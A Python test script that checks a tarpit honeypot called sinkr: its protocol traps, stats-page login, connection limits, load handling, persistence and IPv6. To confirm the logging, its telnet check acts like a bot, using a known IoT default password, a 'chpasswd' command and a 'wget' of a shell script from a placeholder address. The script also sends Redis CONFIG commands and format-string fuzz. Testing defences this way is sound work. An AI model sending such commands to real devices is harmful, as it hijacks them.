#!/usr/bin/env python3
"""Checks a running sinkr, on Linux or on the real board.

check.py ADDRESS GROUP [--sources 10.99 --dev trap0]
Groups that need many clients add source addresses to --dev (needs root there).
"""
import argparse, base64, ftplib, gzip, json, os, random, smtplib, socket, ssl, subprocess, sys, threading, time

p = argparse.ArgumentParser()
p.add_argument("host")
p.add_argument("group")
p.add_argument("--sources")
p.add_argument("--dev")
p.add_argument("--console", help="only on Linux, for the light")
p.add_argument("--page", type=int, default=4040, help="port of the stats page")
p.add_argument("--password", default="test", help="of the stats page")
a = p.parse_args()
AUTH = b"Authorization: Basic " + base64.b64encode(b"sinkr:" + a.password.encode()) + b"\r\n"
failed = 0


def check(ok, what):
    global failed
    failed += not ok
    print(f"{a.group}: {'ok  ' if ok else 'FAIL'} {what}", flush=True)


def source(n):
    ip = f"{a.sources}.{1 + n // 250}.{1 + n % 250}"
    subprocess.run(["ip", "addr", "replace", ip + "/32", "dev", a.dev], check=True)
    return ip


def connect(port, src=None, host=None, timeout=5):
    return socket.create_connection((host or a.host, port), timeout, (src, 0) if src else None)


def http(request, host=None, timeout=5, auth=AUTH):
    """Returns (head, body), reading until the server closes."""
    request = request.replace(b"\r\n\r\n", b"\r\n" + auth + b"\r\n")
    s = connect(a.page, host=host, timeout=timeout)
    s.sendall(request)
    data = b""
    while chunk := s.recv(65536):
        data += chunk
    s.close()
    head, _, body = data.partition(b"\r\n\r\n")
    return head, body


def stats(host=None):
    return json.loads(http(b"GET /stats.json HTTP/1.1\r\nHost: x\r\n\r\n", host)[1])


def is_open(s):
    """True while the other side has not hung up. Reads away what came in."""
    s.setblocking(False)
    try:
        while True:
            if not s.recv(65536):
                return False
    except BlockingIOError:
        return True
    except OSError:
        return False


def wait_for(what, seconds):
    start = time.time()
    while time.time() - start < seconds:
        try:
            if what():
                return time.time() - start
        except OSError:
            pass
        time.sleep(0.5)
    return None


def protocols():
    got, threads = {}, []

    def listen(port, src, seconds, talk=b""):
        s = connect(port, src)
        s.sendall(talk)
        s.settimeout(1)
        data, end, alive = b"", time.time() + seconds, True
        while time.time() < end and alive:
            try:
                chunk = s.recv(4096)
                data += chunk
                alive = bool(chunk)
            except TimeoutError:
                pass
            except OSError:
                alive = False
        got[port] = (data, alive)

    def telnet(src):
        s = connect(23, src, timeout=20)
        s.sendall(b"\xff\xfd\x01\xff\xfa\x18\x00xterm\xff\xf0")
        data = b""
        def until(word):
            nonlocal data
            while word not in data:
                data += s.recv(64)
        until(b"login:")
        s.sendall(b"ro<b>ot\r\n")
        until(b"Password: ")
        got["name"] = json.dumps(stats()["log"])
        s.sendall(b"hunter2secret\r\n")
        until(b"Login incorrect")
        data = b""
        until(b"login:")
        s.sendall(b"root\r\nxc3511\r\n")
        until(b"# ")
        s.sendall(b"enable\r\necho root:s3cretword|chpasswd\r\nsu\r\ns3cretword\r\nwget http://1.2.3.4/x.sh\r\n")
        time.sleep(1)
        got["telnet"] = json.dumps(stats())

    def redis(src):
        time.sleep(3)  # after the burst, or the log of 16 events is too short
        s = connect(6379, src)
        s.sendall(b"*3\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$8\r\nsome\r\nxy\r\n*2\r\n$4\r\nAUTH\r\n$10\r\ns3cretword\r\n")
        s.sendall(b"INFO server\r\nconfig set masterauth s3cretword\r\n")
        time.sleep(1)
        got["redis"] = [e[5] for e in stats()["log"] if e[1] == 3]
        time.sleep(35)

    def postgres(src):
        s = connect(5432, src)
        s.sendall(b"\0\0\0\x08\x04\xd2\x16\x2f")
        first = s.recv(10)
        s.sendall(b"\0\0\0\x2a\0\x03\0\0database\0shop\0us")
        time.sleep(0.2)
        s.sendall(b"er\0post<gres\0\0")
        s.settimeout(3)
        got["postgres"] = first + s.recv(10)
        got["postgres name"] = [e[5] for e in stats()["log"] if e[1] == 2]
        time.sleep(35)
        got["postgres open"] = is_open(s)

    def tls(src):
        s = connect(443, src)
        s.settimeout(None)
        try:
            ssl._create_unverified_context().wrap_socket(s)
        except OSError as e:
            got["tls"] = e

    clients = {
        "ssh": ["ssh", "-F", "none", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes",
                "-o", "UserKnownHostsFile=/dev/null", f"root@{a.host}"],
        "curl": ["curl", "-s", "-o", "/dev/null", f"http://{a.host}/.env"],
        "curl https": ["curl", "-sk", "-o", "/dev/null", f"https://{a.host}/"],
        "curl 8080": ["curl", "-s", "-o", "/dev/null", f"http://{a.host}:8080/admin.php"],
    }
    for name, make in {"ftplib": lambda: ftplib.FTP(a.host), "smtplib": lambda: smtplib.SMTP(a.host)}.items():
        t = threading.Thread(target=make, daemon=True, name=name)
        threads.append(t)
    procs = {n: subprocess.Popen(c, stdin=subprocess.DEVNULL, stderr=subprocess.DEVNULL) for n, c in clients.items()}
    ports = [22, 2222, 2323, 8080, 21, 25, 3306, 6379, 5900, 443, 445, 3389, 5555, 2375, 5432]
    workers = [threading.Thread(target=listen, args=(q, source(i), 42, b"GET / HTTP/1.1\r\n\r\n" if q in (8080, 2375) else b""))
               for i, q in enumerate(ports)]
    workers += [threading.Thread(target=f, args=(source(50 + i),)) for i, f in enumerate((telnet, redis, postgres))]
    threads.append(threading.Thread(target=tls, args=(source(60),), daemon=True, name="ssl"))
    for t in threads + workers:
        t.start()
    time.sleep(6)
    names = {t[0]: t[3] for t in stats()["traps"]}
    check(all(names.values()), f"every trap holds someone: {names}")
    for t in workers:
        t.join()

    for name, proc in procs.items():
        check(proc.poll() is None, f"{name} still stuck after 42 s")
        proc.kill()
    for t in threads:
        check(t.is_alive(), f"Python {t.name} still stuck")
    for q in ports:
        check(got[q][1] and len(got[q][0]) > 1, f"port {q} still open, {len(got[q][0])} bytes in 42 s")
    lines = (got[22][0] + got[2222][0]).split(b"\r\n")
    check(not any(x.startswith(b"SSH-") for x in lines), "no SSH line starts with SSH-")
    check(got[3306][0].startswith(b"\xff\xff\xff\x00\x0a"), "MySQL header")
    check(got[6379][0].startswith(b"$536870912\r\n"), "Redis header")
    check(b"RFB 003.008\n".startswith(got[5900][0][:12]), "VNC version, byte by byte")
    check(got[21][0].startswith(b"220-") and got[25][0].startswith(b"220-"), "FTP and SMTP lines")
    check(got["postgres"] == b"NE\0\0\x75\x30" and got["postgres open"], f"PostgreSQL refuses encryption, then sends an endless error: {got['postgres']}")
    check("post_gres" in got["postgres name"], f"PostgreSQL user name logged: {got['postgres name']}")
    check(got[5432][0].startswith(b"E\0\0\x75\x30"), "PostgreSQL traps silent clients too")
    check(b"200 OK" in got[8080][0] and got[8080][0].count(b"<p>") > 3, "endless web page")
    check(got["redis"][::-1][-4:] == ["CONFIG SET some__xy", "AUTH ...", "INFO server", "config ..."], f"Redis commands: {got['redis']}")
    s = json.loads(got["telnet"])
    sent = [e[5] for e in s["log"] if e[1] == 3 and e[2] == 1][::-1]
    check(sent == ["enable", "echo ...", "su", "wget http://1.2.3.4/x.sh"], f"Telnet commands: {sent}")
    check(s["pass"] == [["xc3511", 1]] and s["other"] == 1, f"passwords: {s['pass']}, other {s['other']}")
    text = got["name"] + got["telnet"] + json.dumps(got["redis"]) + json.dumps(stats())
    check("ro_b_ot" in text, "login name shown, filtered")
    check("hunter2" not in text and "s3cret" not in text, "password not shown")


def limits():
    head, body = http(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
    check(b"200 OK" in head and b"stats.json" in gzip.decompress(body), f"page loads, {len(body)} bytes")
    rest = gzip.decompress(body).replace(b'<a href="https://github.com/timvisee/sinkr"', b"")
    check(b"://" not in rest, "page loads nothing from elsewhere, only links to the source")
    check(b"204" in http(b"GET /favicon.ico HTTP/1.0\r\n\r\n")[0], "favicon answered")

    def login(text, name=b"Authorization", scheme=b"Basic"):
        return name + b": " + scheme + b" " + base64.b64encode(text) + b"\r\n"
    right = b"sinkr:" + a.password.encode()
    bad = [b"", login(right[:-1]), login(right + b"x"), login(b"root" + right[5:]), login(b""), login(right, scheme=b"Bearer"),
           login(right, name=b"X-Authorization"), AUTH.replace(b"Basic ", b"Basic  "), AUTH.swapcase(), AUTH[:-3] + b"\r\n"]
    for path in (b"/", b"/stats.json", b"/reset"):
        got = [http(b"GET " + path + b" HTTP/1.1\r\nHost: x\r\n\r\n", auth=x) for x in bad]
        check(all(b" 401 " in h and b"WWW-Authenticate: Basic" in h and not b for h, b in got), f"{path.decode()} needs the password")
    for x in (login(right, name=b"AUTHORIZATION", scheme=b"basic"), b"A: b\r\n" + AUTH + b"C: d\r\n"):
        check(b"200 OK" in http(b"GET /stats.json HTTP/1.1\r\n\r\n", auth=x)[0], "right password accepted")

    ssh = subprocess.Popen(["ssh", "-F", "none", "-o", "BatchMode=yes", f"root@{a.host}"], stderr=subprocess.DEVNULL)
    curl = subprocess.Popen(["curl", "-s", f"http://{a.host}/x"], stdout=subprocess.DEVNULL)
    fake = connect(8080)
    fake.sendall(b"GET /y HTTP/1.1\r\nHost: x\r\nUSER-AGENT:  Mozilla/5.0 zgrab/0.x\r\nX-User-Agent: no\r\n\r\n")
    time.sleep(1.5)
    names = sorted(e[5] for e in stats()["log"] if e[1] == 4)
    check(len(names) == 3 and names[0].startswith("SSH-2.0-OpenSSH") and names[1].startswith("curl/")
          and names[2] == "zgrab/0.x", f"clients named: {names}")
    ssh.kill(), curl.kill(), fake.close()
    check(wait_for(lambda: stats()["now"] == 0, 5) is not None, "they leave")

    held = [connect(22) for _ in range(12)]
    time.sleep(1.5)
    alive = sum(map(is_open, held))
    s = stats()
    check(alive == 8, f"{alive} of 12 connections from one address stay")
    check(s["now"] == 8 and s["away"] == 4, f"stats agree: now {s['now']}, away {s['away']}")
    own = held[0].getsockname()[0]
    check(all(b[3] == own for b in s["bots"]), f"full IPv4 address shown: {s['bots'][0][3]}")
    for h in held:
        h.close()
    check(wait_for(lambda: stats()["now"] == 0, 5) is not None, "slots free after hang-up")

    decoys = [connect(80) for _ in range(3)]
    decoys[0].sendall(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
    decoys[1].sendall(b"GET /stats.json HTTP/1.1\r\nHost: x\r\n\r\n")
    time.sleep(1.5)
    s = stats()
    paths = {e[5] for e in s["log"] if e[1] == 0}
    check(s["now"] == 3 and {"/", "/stats.json"} <= paths, f"port 80 traps page requests too: now {s['now']}")
    time.sleep(6)
    seen = [d.recv(65536) for d in decoys]
    check(all(b"200 OK" in d and b"wasted" not in d and b"gzip" not in d for d in seen) and all(map(is_open, decoys)),
          "port 80 never shows the stats, silent client stuck too")
    for d in decoys:
        d.close()
    check(wait_for(lambda: stats()["now"] == 0, 5) is not None, "port 80 slots free again")

    idle = connect(a.page)
    start = time.time()
    idle.settimeout(12)
    try:
        ended = idle.recv(1) == b""
    except ConnectionResetError:
        ended = True
    check(ended and 4 < time.time() - start < 8, f"silent page client dropped after {time.time() - start:.1f} s")

    slow = connect(a.page)
    for part in (b"GE", b"T /stats.js", b"on HTTP/1.1\r", b"\nHost: x\r\n" + AUTH[:30], AUTH[30:] + b"\r", b"\n"):
        slow.sendall(part)
        time.sleep(0.2)
    check(b"200 OK" in slow.recv(100), "request in small pieces")

    traps = [b"GET /.env HTTP/1.1\r\n\r\n", b"POST / HTTP/1.1\r\n\r\n", b"GET /?a HTTP/1.1\r\n\r\n",
             b'GET /<script>"\\\x01%s HTTP/1.1\r\n\r\n', b"GET /" + b"A" * 3000 + b" HTTP/1.1\r\n\r\n",
             b"GET / HTTP/1.1\r\nX: " + b"y" * 6000 + b"\r\n\r\n"]
    held = []
    for t in traps:
        held.append(connect(a.page))
        held[-1].sendall(t)
    time.sleep(1.5)
    s = stats()
    paths = [e[5] for e in s["log"] if e[1] == 0]
    check(s["now"] == 5, f"5 odd requests stuck, long but valid one answered: now {s['now']}")
    check("/.env" in paths and "/_script_____s" in paths, f"paths filtered: {[x[:20] for x in paths]}")

    idlers = [connect(a.page) for _ in range(20)]
    check(stats()["max"] > 0, "stats load while 20 silent clients crowd the page port")


def load():
    held, top = [], stats()["max"]
    for goal in (20, 60, 96, 180, top, top + 50):
        while len(held) < goal:
            n = len(held)
            held.append(connect([22, 23, 2222, 8080, 21, 25, 3306, 6379, 5900][n % 9], source(n // 4)))
        time.sleep(3)
        times = []
        for _ in range(6):
            t = time.time()
            s = stats()
            times.append(time.time() - t)
        ping = subprocess.run(["ping", "-c3", "-i0.2", "-W1", a.host], capture_output=True).returncode == 0
        check(s["now"] == min(goal, top) and len(s["bots"]) == s["now"] and ping,
              f"{goal} opened: {s['now']} held, {s['away']} away, ping {'ok' if ping else 'lost'}, stats in {max(times):.2f} s at most")
    for h in held:
        h.close()
    took = wait_for(lambda: stats()["now"] == 0, 20)
    check(took is not None, "all slots free after hang-up")
    held = [connect(22, source(n // 4)) for n in range(stats()["max"])]
    time.sleep(2)
    check(stats()["now"] == top, f"fills to {top} a second time")


def vanish():
    held, ips = [], set()
    for n in range(200):
        ips.add(source(n // 4))
        held.append(connect([22, 23, 8080, 3306, 5900, 25][n % 6], source(n // 4)))
    time.sleep(2)
    check(stats()["now"] == 200, "200 bots held")
    for ip in ips:  # their packets now go nowhere, like a pulled cable
        subprocess.run(["ip", "addr", "del", ip + "/32", "dev", a.dev], check=True)
    took = wait_for(lambda: stats()["now"] == 0, 100)
    check(took is not None and took < 75, f"vanished bots gone after {took and round(took)} s")
    fresh = [connect(22, source(100 + n // 4)) for n in range(stats()["max"])]
    time.sleep(2)
    check(stats()["now"] == stats()["max"], "all slots usable again")


def garbage():
    rnd = random.Random(1)
    ports = [22, 23, 80, 8080, 21, 25, 3306, 6379, 5900, 5432, a.page, a.page, 23]
    end = time.time() + 35
    count, refused = 0, 0
    while time.time() < end:
        try:
            s = connect(rnd.choice(ports), source(rnd.randrange(100)), timeout=2)
            data = rnd.randbytes(rnd.choice((1, 20, 700, 5000)))
            if rnd.random() < 0.4:
                data = rnd.choice((b"GET ", b"GET /", b"\r\n" * 500, b"\xff\xfa", b"root\r\n" * 200, b"%s%n" * 50)) + data
            s.settimeout(0.3)
            s.sendall(data)
            if rnd.random() < 0.7:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, b"\1\0\0\0\0\0\0\0")
            s.close()
            count += 1
        except OSError:
            refused += 1
    check(count > 300, f"{count} bad connections sent, {refused} cut short")
    took = wait_for(lambda: stats()["now"] == 0, 75)
    check(took is not None, f"all slots free {took and round(took)} s later")
    s = stats()
    check(s["up"] > 30, f"no restart, up {s['up']} s, {s['caught']} caught")


def lights():
    def seen():
        return [int(x.split()[1]) for x in open(a.console, errors="replace") if x.startswith("light ")]

    off, red, green, yellow, purple, white = 0, 1, 2, 3, 5, 7
    time.sleep(1)
    before = seen()
    check(4 in before and before[-1] == green, f"blinks blue without network, then green: {before}")
    s = connect(6379, source(0))
    time.sleep(1)
    check(seen()[len(before):] == [red, off, green], f"red flash for a catch: {seen()[len(before):]}")
    before = seen()
    s.sendall(b"INFO\r\n")
    time.sleep(1)
    check(seen()[len(before):] == [white, off, green], f"white flash for a command: {seen()[len(before):]}")
    held, half = [], stats()["max"] // 2
    for goal, color in ((half - 2, green), (half - 1, yellow), (2 * half - 2, yellow), (2 * half - 1, purple)):
        while len(held) < goal:
            held.append(connect(22, source(1 + len(held) // 4)))
        time.sleep(1)
        check(seen()[-1] == color, f"{goal + 1} stuck: colour {seen()[-1]}")
    before = seen()
    time.sleep(2)
    check(seen() == before, "steady while nothing happens")
    for h in held:
        h.close()
    time.sleep(2)
    check(seen()[-1] == green, "green again when they left")


def persist():
    s = connect(6379, source(0))
    s.sendall(b"INFO keepme\r\n")
    time.sleep(1.5)
    s.close()
    head, _ = http(b"GET /reset HTTP/1.1\r\nHost: x\r\n\r\n")
    check(b"303" in head and b"Location: /\r\n" in head, "/reset leads back to the page")
    s = stats()
    check(s["caught"] == s["wasted"] == s["now"] == 0 and not s["log"] and not s["top"], "/reset clears everything")

    held = [connect(p, source(1)) for p in (22, 23, 6379)]
    held[2].sendall(b"INFO keepme\r\n")
    time.sleep(2)
    http(b"GET /reset HTTP/1.1\r\nHost: x\r\n\r\n")
    s = stats()
    check(s["now"] == s["caught"] == 3 and s["wasted"] < 3, f"/reset keeps stuck bots: now {s['now']}, caught {s['caught']}")
    check(b"401" in http(b"GET /reset HTTP/1.1\r\n\r\n", auth=b"")[0] and stats()["caught"] == 3, "/reset without password does nothing")
    decoy = connect(80, source(1))
    decoy.sendall(b"GET /reset HTTP/1.1\r\nHost: x\r\n\r\n")
    time.sleep(0.5)
    check(stats()["caught"] == 4, "/reset on port 80 is just a trap")
    held[2].sendall(b"INFO again\r\n")
    time.sleep(1)
    held[2].close()
    time.sleep(5)  # longer than the save interval of the Linux build
    json.dump(stats(), open(a.console + ".saved", "w"))


def restored():
    old, s = json.load(open(a.console + ".saved")), stats()
    check(s["up"] < 30 and s["now"] == 0, f"restarted, up {s['up']} s")
    check(s["caught"] == old["caught"] == 4, f"caught survives: {s['caught']}")
    check(old["wasted"] - 16 <= s["wasted"] <= old["wasted"] and s["wasted"] > 0, f"wasted time survives: {old['wasted']} s, now {s['wasted']} s")
    check([t[4] for t in s["traps"]] == [t[4] for t in old["traps"]], "counts per trap survive")
    totals = [[t[6] for t in x["traps"]] for x in (old, s)]
    check(sum(totals[1]) > 0 and all(o - 5 <= n <= o for o, n in zip(*totals)) and abs(sum(totals[1]) - s["wasted"]) <= len(totals[1]),
          f"total time per trap survives: {[t for t in totals[1] if t]}, together {s['wasted']} s")
    check(s["top"] == old["top"] and s["top"], f"longest visits survive: {s['top']}")
    check([e[1:] for e in s["log"]] == [e[1:] for e in old["log"]] and all(0 <= e[0] < 60 for e in s["log"]),
          f"events survive, newest {s['log'][0][0]} s ago")


def damaged():
    s = stats()
    check(s["caught"] == 0 and not s["log"], "damaged flash: starts empty")
    connect(22).close()
    check(wait_for(lambda: stats()["caught"] == 1, 5) is not None, "and still works")


def ipv6():
    def address():
        out = subprocess.run(["ping", "-6", "-c2", "-W1", "ff02::1%" + a.dev], capture_output=True, text=True).stdout
        macs = [w.rstrip(":").split("%")[0] for w in out.split() if w.startswith("fe80")]
        for link in macs:
            host = "fd99::" + link.removeprefix("fe80::")
            try:
                connect(a.page, host=host, timeout=2).close()
                return host
            except OSError:
                pass
    host = None
    for _ in range(10):
        host = host or address()
    check(host is not None, f"address by router advertisement: {host}")
    if host is None:
        return
    held = [connect(22, host=host) for _ in range(12)]
    time.sleep(1.5)
    s = stats(host)
    check(s["now"] == 8 and s["away"] == 4, f"limit works: now {s['now']}, away {s['away']}")
    own = held[0].getsockname()[0]
    check(s["bots"][0][3] == own, f"full IPv6 address shown: {s['bots'][0][3]}")
    check(stats()["now"] == 8, "IPv4 works next to it")


if wait_for(lambda: stats(), 40) is None:
    check(False, "board answers")
    sys.exit(1)
globals()[a.group]()
sys.stdout.flush()
os._exit(1 if failed else 0)
